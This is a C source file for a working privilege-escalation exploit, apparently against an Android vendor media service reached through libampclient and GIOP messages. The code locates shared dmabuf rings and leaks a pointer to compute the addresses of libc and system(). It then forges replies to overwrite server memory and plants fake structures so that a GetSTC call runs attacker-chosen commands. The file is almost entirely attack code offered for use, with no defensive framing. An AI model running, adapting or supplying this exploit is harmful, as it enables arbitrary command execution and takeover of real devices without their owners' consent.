/* x53: RCE via DDL_CLK_GetSTC -> avclock_get_stc64 -> blx *(arg+0x30) = system(cmd)
 *
 * Chain:
 *   obj+0x50 (K+0x64) = handleVA  -> *(handle+0x14) = argVA
 *   arg: +0x00 "cmd", +0x30 system|thumb, +0x34=1, +0x3c=1
 *   obj+0x44 (K+0x58) = 0         -> mutex skipped
 *   obj+0x18 (K+0x2c) = 1         -> state in {1,2,3}; AV task only dives on 2
 *
 * Fake structs embedded INSIDE the GetSTC tx record args — guaranteed
 * server-readable (unlike rx+0x900 which faulted: server rx map < 0x918).
 * handleVA written via Ping-echo into K+0x64.
 *
 * tx VA hedge: true record VA = tx_sva + wr3 + [0x40?] — unknown delta,
 * so handle/arg triplets are placed for delta in {-0x40, 0, +0x40}.
 */
#define _GNU_SOURCE
#include <stdio.h>
#include <string.h>
#include <dlfcn.h>
#include <unistd.h>
#include <stdlib.h>
#include <sys/socket.h>
#include <signal.h>
#include <sys/syscall.h>
#include <errno.h>
typedef int (*f0)(void);typedef int (*f3)(int,void*,void*);
static unsigned *rx,*tx,rx_sva,tx_sva;static unsigned rx_sz=0x1400;
static int dbfd=-1;static unsigned char dbsa[120];static int dbsalen;
static void park(int s){
    int t=syscall(SYS_gettid);char cn[64]={0},d[64];
    snprintf(d,64,"/proc/self/task/%d/comm",t);
    FILE*c=fopen(d,"r");if(c){fgets(cn,63,c);fclose(c);}
    if(strstr(cn,"MVCC")||strstr(cn,"Reply")||strstr(cn,"msgq")||strstr(cn,"ICC"))
        for(;;)pause();
    signal(s,SIG_DFL);raise(s);
}
static void find_bufs(){
    FILE*m=fopen("/proc/self/maps","r");char l[256];
    while(fgets(l,255,m)){unsigned a,b;char nm[160]={0};
        sscanf(l,"%x-%x %*s %*s %*s %*s %159s",&a,&b,nm);
        if(strstr(nm,"dmabuf")&&b-a>=0x1000&&b-a<=0x20000){
            unsigned*p=(void*)a;
            if(p[10]==0x40){
                unsigned char*b2=(unsigned char*)p+0x40;
                if(*(unsigned*)b2==0x504f4947&&b2[7]==0){tx=p;tx_sva=p[4];}
                else if(*(unsigned*)b2==0x504f4947&&b2[7]==1){rx=p;rx_sva=p[4];rx_sz=b-a-0x40;}
            }}}
    fclose(m);
}
static int craft(unsigned char*out,unsigned rid,const unsigned char*tgt,int tlen,const char*op,const unsigned char*args,int alen){
    unsigned char*p=out;
    memcpy(p,"GIOP\x01\x00\x01\x00",8);p+=8;
    p+=4;*(unsigned*)p=0;p+=4;
    *(unsigned*)p=rid;p+=4;
    *(unsigned*)p=1;p+=4;
    *(unsigned*)p=tlen;p+=4;
    memcpy(p,tgt,tlen);p+=tlen;
    while(((p-out)&3))p++;
    int opl=strlen(op)+1;*(unsigned*)p=opl;p+=4;
    memcpy(p,op,opl);p+=opl;
    while(((p-out)&3))p++;
    if(alen){memcpy(p,args,alen);p+=alen;while(((p-out)&3))p++;}
    *(unsigned*)(out+8)=(p-out)-12;
    return p-out;
}
static int minject(unsigned char*giop,int gn){
    unsigned char*b=(unsigned char*)tx+0x40;
    unsigned wr=tx[12];
    memcpy(b+wr,giop,gn);
    __sync_synchronize();
    tx[12]=wr+gn;
    unsigned char z[12]={0};
    int r=sendto(dbfd,z,12,0,(struct sockaddr*)dbsa,dbsalen);
    if(r<0)printf("sendto: %s\n",strerror(errno));
    return r;
}
static int probe_reply(unsigned rid,int maxms,unsigned char**body){
    unsigned char*b=(unsigned char*)rx+0x40;
    for(int t=0;t<maxms;t++){
        int lim=(int)rx[12];if(lim<0||lim>(int)rx_sz-0x40)lim=(int)rx_sz-0x40;
        for(int off=0;off<lim;off++)
            if(*(unsigned*)(b+off)==0x504f4947&&b[off+7]==1
               &&*(unsigned*)(b+off+16)==rid){
                unsigned sz=*(unsigned*)(b+off+8);
                if(sz>0x200)continue;
                if(body)*body=b+off;
                if(memmem(b+off,12+sz,"NO_IMPLEMENT",12))return 2;
                if(memmem(b+off,12+sz,"BAD_PARAM",9))return 3;
                return 1;}
        usleep(2000);
    }
    return 0;
}
static unsigned char req[2048],z4[16]={0};
/* splat a prebuilt record's reply at T-0x10 (rid lands at T, echo at T+0x0c) */
/* calibrated splat: probe the rx[12] drift with a ping whose reply is
 * aimed INSIDE our rx buffer (safe). If it lands at expected offset,
 * conditions are stable -> real splat lands correctly too. */
static unsigned char prb[256];
static int probe_drift_off(unsigned aim_off,unsigned mkrid){
    unsigned char az8[8]={0};
    int L=craft(prb,mkrid,"factory",7,"Ping",az8,8);
    tx[11]=tx[12];__sync_synchronize();
    unsigned w0=rx[12];usleep(3000);
    if(rx[12]!=w0)return -999;
    unsigned wr=rx[12];
    rx[10]=aim_off-0x10-wr;
    __sync_synchronize();
    unsigned char*tb=(unsigned char*)tx+0x40;
    unsigned twr=tx[12];
    memcpy(tb+twr,prb,L);__sync_synchronize();tx[12]=twr+L;
    unsigned char z[12]={0};
    sendto(dbfd,z,12,0,(struct sockaddr*)dbsa,dbsalen);
    for(int i=0;i<4000&&rx[12]==wr;i++)usleep(50);
    rx[10]=0x40;__sync_synchronize();
    unsigned char*b=(unsigned char*)rx+0x40;
    for(unsigned off=0;off<(unsigned)rx_sz-0x50;off+=4)
        if(*(unsigned*)(b+off)==mkrid)
            return (int)(off+0x10-(aim_off));
    return -998;
}
static int probe_drift(){
    int r=probe_drift_off(0x600,0x5ca1ab1e);
    return r;
}
static int nsplat=0;
static int pwrite_rec(unsigned T,unsigned char*rec,int len){
    printf("PWR T=%x\n",T);
    /* tx[11] sync recalibrates server_pos=rx[12] -> drift=0 -> aim T exact */
    tx[11]=tx[12];__sync_synchronize();
    unsigned w0=rx[12];usleep(2000);
    if(rx[12]!=w0){printf("busy\n");return -1;}
    unsigned wr=rx[12];
    rx[10]=T-0x10-rx_sva-wr;
    __sync_synchronize();
    unsigned char*tb=(unsigned char*)tx+0x40;
    unsigned twr=tx[12];
    memcpy(tb+twr,rec,len);__sync_synchronize();tx[12]=twr+len;
    unsigned char z[12]={0};
    sendto(dbfd,z,12,0,(struct sockaddr*)dbsa,dbsalen);
    for(int i=0;i<4000&&rx[12]==wr;i++)usleep(50);
    rx[10]=0x40;__sync_synchronize();tx[11]=tx[12];nsplat++;
    /* post-mortem: where did the splat reply actually land? scan ring for its rid */
    {
        unsigned rid=*(unsigned*)(rec+0x24);
        unsigned char*b=(unsigned char*)rx+0x40;
        int hit=-1;
        for(int off=0;off<(int)rx_sz-0x50;off+=4)
            if(*(unsigned*)(b+off)==rid){hit=off;break;}
        printf("splat T=%x aim=%x land=%s\n",T,(T-0x10)-rx_sva,hit<0?"outside-ring":({static char s[32];snprintf(s,32,"rx+%x",hit+0x40);s;}));
    }
    return 0;
}
int main(int argc,char**argv){
    setvbuf(stdout,0,_IONBF,0);
    struct sigaction sa2;memset(&sa2,0,sizeof(sa2));
    sa2.sa_handler=park;sa2.sa_flags=SA_NODEFER;
    sigaction(SIGSEGV,&sa2,0);sigaction(SIGBUS,&sa2,0);
    void*h=dlopen("/system/vendor/lib/libampclient.so",RTLD_NOW);
    void*o=dlopen("/system/vendor/lib/libOSAL.so",RTLD_NOW);
    ((f0)dlsym(o,"MV_OSAL_Init"))();
    char*cfg[]={"client","iiop:1.0//127.0.0.1:999/AMP::FACTORY/factory"};
    unsigned out[32]={0};
    ((f3)dlsym(h,"AMP_Initialize"))(2,cfg,out);
    FILE*df=fopen("/data/local/tmp/db.bin","r");
    if(df){int f2;unsigned sl2;unsigned char sa2[120];
        while(fread(&f2,4,1,df)==1&&fread(&sl2,4,1,df)==1&&fread(sa2,1,sl2,df)==sl2){
            dbfd=f2;dbsalen=sl2;memcpy(dbsa,sa2,sl2);}
        fclose(df);}
    find_bufs();
    printf("tx_sva=%x rx_sva=%x dbfd=%d rxsz=%x\n",tx_sva,rx_sva,dbfd,rx_sz);
    if(!tx||!rx||dbfd<0)return 1;
    unsigned char a[16]={0,0,0,0,2,0,0,0,0,0,0,0,0,0,0,0};
    int rn=craft(req,0xdead3000,"factory",7,"CreateComponent",a,12);
    minject(req,rn);
    unsigned char*body=0;unsigned K=0;
    int pr0=probe_reply(0xdead3000,1500,&body);
    if(pr0==1)
        K=*(unsigned*)(body+0x0c+*(unsigned*)(body+8)-4);
    printf("K=%x pr0=%d\n",K,pr0);
    if(pr0==1&&body){for(int i=0;i<0x50;i++)printf("%02x",body[i]);printf("\n");}
    if(!K)return 2;
    unsigned PL=0;
    /* no warmup: one QueryInfo, long wait */
    rn=craft(req,0xdead4000,(unsigned char*)&K,4,"QueryInfo",z4,4);
    minject(req,rn);body=0;
    int w=probe_reply(0xdead4000,8000,&body);
    printf("qi0 w=%d\n",w);
    if(w==1)PL=*(unsigned*)(body+0x20);
    for(int q=1;q<10&&!PL;q++){
        rn=craft(req,0xdead4000+q,(unsigned char*)&K,4,"QueryInfo",z4,4);
        minject(req,rn);body=0;
        if(probe_reply(0xdead4000+q,1500,&body)==1){
            PL=*(unsigned*)(body+0x20);
            if(!PL){printf("q%d repl:",q);
                for(int i=0;i<0x40;i++)printf("%02x",body[i]);
                printf("\n");}
        }
    }
    if(!PL){
        printf("LEAK FAIL rx-scan:\n");
        unsigned char*rb=(unsigned char*)rx+0x40;
        for(int off=0;off+0x40<(int)rx_sz;off++){
            if(*(unsigned*)(rb+off)==0x504f4947&&rb[off+7]==1){
                unsigned sz=*(unsigned*)(rb+off+8),rid=*(unsigned*)(rb+off+16);
                printf("  off=%x rid=%x sz=%x\n",off,rid,sz);
                if(rid>=0xdead4000&&rid<0xdead5000){
                    for(int i=0;i<0x50&&i<12+sz;i++)printf("%02x",rb[off+i]);
                    printf("\n");}}}
        return 3;}
    unsigned libc=PL-0x51c2d, system=libc+0x46991;
    printf("libc=%x system=%x\n",libc,system);
    const char*cmd=(argc>1)?argv[1]:"echo u:r:ampservice:s0>/proc/self/comm";

    unsigned char r1[256], r2[256], r4[256], g3[2048];
    unsigned char az8[8]={0};
    int L1=craft(r1,0,"factory",7,"Ping",az8,8);       /* W1: rid=0 -> mutex=0 */
    int L2=craft(r2,0xabad0001,"factory",7,"Ping",az8,8); /* W2: rid lo byte=1 -> state=1 + marker */
    int L4=craft(r4,0,"factory",7,"Ping",az8,8);       /* W4: restore */
    unsigned char az[0x200]; memset(az,0,sizeof az);
    int L3=craft(g3,0xdead6000,(unsigned char*)&K,4,"GetSTC",az,0x1c0);
    unsigned aoff=L3-0x1c0;

    /* double contiguous probe: both aimed at rx+0x600, different rids */
    {
        unsigned char az8[8]={0};
        int Lp=craft(prb,0x5ca1aa01,"factory",7,"Ping",az8,8);
        unsigned char prb2[256];
        int Lp2=craft(prb2,0x5ca1aa02,"factory",7,"Ping",az8,8);
        tx[11]=tx[12];__sync_synchronize();
        unsigned w0=rx[12];usleep(2000);
        unsigned wr=rx[12];
        rx[10]=0x600-0x10-wr;__sync_synchronize();
        unsigned char*tb=(unsigned char*)tx+0x40;
        unsigned twr=tx[12];
        memcpy(tb+twr,prb,Lp);memcpy(tb+twr+Lp,prb2,Lp2);
        __sync_synchronize();tx[12]=twr+Lp+Lp2;
        unsigned char z[12]={0};
        sendto(dbfd,z,12,0,(struct sockaddr*)dbsa,dbsalen);
        usleep(300000);
        rx[10]=0x40;__sync_synchronize();
        unsigned char*b=(unsigned char*)rx+0x40;
        int h1=-1,h2=-1;
        for(unsigned o=0;o<(unsigned)rx_sz-0x50;o+=4){
            if(*(unsigned*)(b+o)==0x5ca1aa01)h1=o;
            if(*(unsigned*)(b+o)==0x5ca1aa02)h2=o;
        }
        printf("double-probe wr=%x h1=%x h2=%x\n",wr,h1<0?0:h1+0x40,h2<0?0:h2+0x40);
    }
    /* W2 state=1 splat: first record after sync -> exact */
    pwrite_rec(K+0x2c,r2,L2);
    {
        rn=craft(req,0xdead5100,(unsigned char*)&K,4,"GetState",z4,4);
        minject(req,rn);body=0;
        if(probe_reply(0xdead5100,900,&body)==1&&body){
            printf("gs1:");for(int i=0;i<0x24;i++)printf("%02x",body[i]);printf("\n");}
        body=0;
    }

    char cmds[64][64];int ncmd=0;
    for(int ci=1;ci<argc&&ncmd<64;ci++){
        if(argv[ci][0]=='@'){
            FILE*f=fopen(argv[ci]+1,"r");
            while(f&&fgets(cmds[ncmd],63,f)){
                char*t=cmds[ncmd];int l=strlen(t);
                while(l&&(t[l-1]=='\n'||t[l-1]=='\r'))t[--l]=0;
                if(l)ncmd++;
            }
            if(f)fclose(f);
        } else {strncpy(cmds[ncmd],argv[ci],63);cmds[ncmd][63]=0;ncmd++;}
    }
    for(int ci=0;ci<ncmd;ci++){
        char*cmd=cmds[ci];
        unsigned wr0=tx[12];
        unsigned wr3=wr0+L1;
        unsigned R=tx_sva+wr3+aoff;
        unsigned char*B=g3+aoff;
        memset(B,0,0x1c0);
        *(unsigned*)(B+0x14)=R+0x180;
        *(unsigned*)(B+0x54)=R+0xC0;
        *(unsigned*)(B+0x94)=R+0xC0;
        *(unsigned*)(B+0x18)=R+0x80;
        *(unsigned*)(B+0x58)=R+0x80;
        *(unsigned*)(B+0x98)=R+0x80;
        for(int i=0;i<3;i++){
            unsigned char*g=B+0xC0+0x40*i;
            memcpy(g,cmd,strlen(cmd)+1);
            *(unsigned*)(g+0x30)=system;
            *(unsigned*)(g+0x34)=1;
            *(unsigned*)(g+0x3c)=1;
        }
        *(unsigned*)(r1+L1-4)=R+0x40;
        pwrite_rec(K+0x58,r1,L1);
        minject(g3,L3);
        body=0;
        int pr=probe_reply(0xdead6000,1200,&body);
        printf("[%d] getstc pr=%d body=%p cmd=%s\n",ci+1,pr,body,cmd);
        if(body){printf("g3:");for(int i=0;i<0x30;i++)printf("%02x",body[i]);printf("\n");body=0;}
        pwrite_rec(K+0x58,r4,L4);
    }
    /* free the component slot: Close then Destroy */
    rn=craft(req,0xdead8000,(unsigned char*)&K,4,"Close",z4,4);
    minject(req,rn);
    printf("close pr=%d\n",probe_reply(0xdead8000,1500,&body));
    rn=craft(req,0xdead9000,(unsigned char*)&K,4,"Destroy",z4,4);
    minject(req,rn);
    printf("destroy pr=%d\n",probe_reply(0xdead9000,1500,&body));
    return 0;
}
